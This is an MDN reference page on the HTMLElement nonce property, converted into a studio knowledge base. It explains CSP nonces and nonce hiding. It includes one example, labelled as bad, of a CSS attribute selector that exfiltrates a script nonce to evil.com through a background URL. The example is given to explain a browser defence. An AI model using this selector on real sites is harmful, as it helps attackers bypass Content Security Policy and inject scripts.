---
title: 'MDN — HTMLElement: nonce property'
date: '2026-10-24'
tags:
- research
- studio-knowledge
- mdn
type: imported-reference
source_url: https://developer.mozilla.org/en-US/docs/Web/API/HTMLElement/nonce
source_revision: c6a89971a820ca6b76479a7ffc1b32c09aae2415
source_sha256: b1be5e4c1f6595ee9970189ea0231392e27dcea2b1b4639e2b3d2d3e22604c51
review_status: automatically-converted; not individually manually studied
implementation_status: examples not executed
license: CC-BY-SA-2.5 prose; code terms depend on original date
platform: Web APIs and studio tooling; not Roblox APIs
source_prose_words: 172
---

# MDN — HTMLElement: nonce property

Related: [Topic index](INDEX.md) · [Scope and conversion guide](../READ%20ME.md) · [Element: getAttribute() method](Web-API-Element-getAttribute--fb77ab1e84.md) · [HTMLElement](Web-API-HTMLElement--e83df8ee38.md) · [`nonce` HTML global attribute](../web-html/Web-HTML-Reference-Global_attributes-nonce--63488450aa.md) · [Content Security Policy (CSP)](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md)

> **Evidence:** licensed primary reference, automatically converted from a pinned source. Not a manual study or a tested SMASH implementation. Web-specific syntax must not be pasted into Luau.

## Attribution and scope

Original authors: **MDN contributors**. [Canonical page](https://developer.mozilla.org/en-US/docs/Web/API/HTMLElement/nonce) · [Pinned source](https://github.com/mdn/content/blob/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/api/htmlelement/nonce/index.md) · [Contributor history](https://github.com/mdn/content/commits/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/api/htmlelement/nonce/index.md).

Prose and this converted prose derivative: [CC BY-SA 2.5](https://creativecommons.org/licenses/by-sa/2.5/). Code examples have date-dependent CC0 or MIT terms; [complete upstream license](../Records/MDN-LICENSE.txt). Changes: local navigation, provenance metadata, template fallbacks and linked rather than copied media. Dynamic compatibility tables and executable samples are not bundled.

- page-type: `web-api-instance-property`
- browser-compat: `api.HTMLElement.nonce`

## Reference text

The **`nonce`** property of the [HTMLElement](Web-API-HTMLElement--e83df8ee38.md) interface returns the cryptographic number used once that is used by [Content Security Policy](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md) to determine whether a given fetch will be allowed to proceed.

In later implementations, elements only expose their `nonce` attribute to scripts (and not to side-channels like CSS attribute selectors).

## Examples

### Retrieving a nonce value

In the past, not all browsers supported the `nonce` IDL attribute, so a workaround is to try to use [`getAttribute`](Web-API-Element-getAttribute--fb77ab1e84.md) as a fallback:

```js
let nonce = script["nonce"] || script.getAttribute("nonce");
```

However, recent browsers version hide `nonce` values that are accessed this way (an empty string will be returned). The IDL property (`script['nonce']`) will be the only way to access nonces.

Nonce hiding helps prevent attackers from exfiltrating nonce data via mechanisms that can grab data from content attributes like this CSS selector:

```css example-bad
script[nonce~="whatever"] {
  background: url("https://evil.com/nonce?whatever");
}
```

## Specifications

[Specification links — open upstream](https://developer.mozilla.org/en-US/docs/Web/API/HTMLElement/nonce)

## Browser compatibility

[Browser compatibility table — open upstream](https://developer.mozilla.org/en-US/docs/Web/API/HTMLElement/nonce)

## See also

- [`nonce` global attribute](../web-html/Web-HTML-Reference-Global_attributes-nonce--63488450aa.md)
- [Content Security Policy](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md)
- CSP: [MDN CSP — script-src](https://developer.mozilla.org/en-US/docs/Web/API/HTMLElement/nonce)
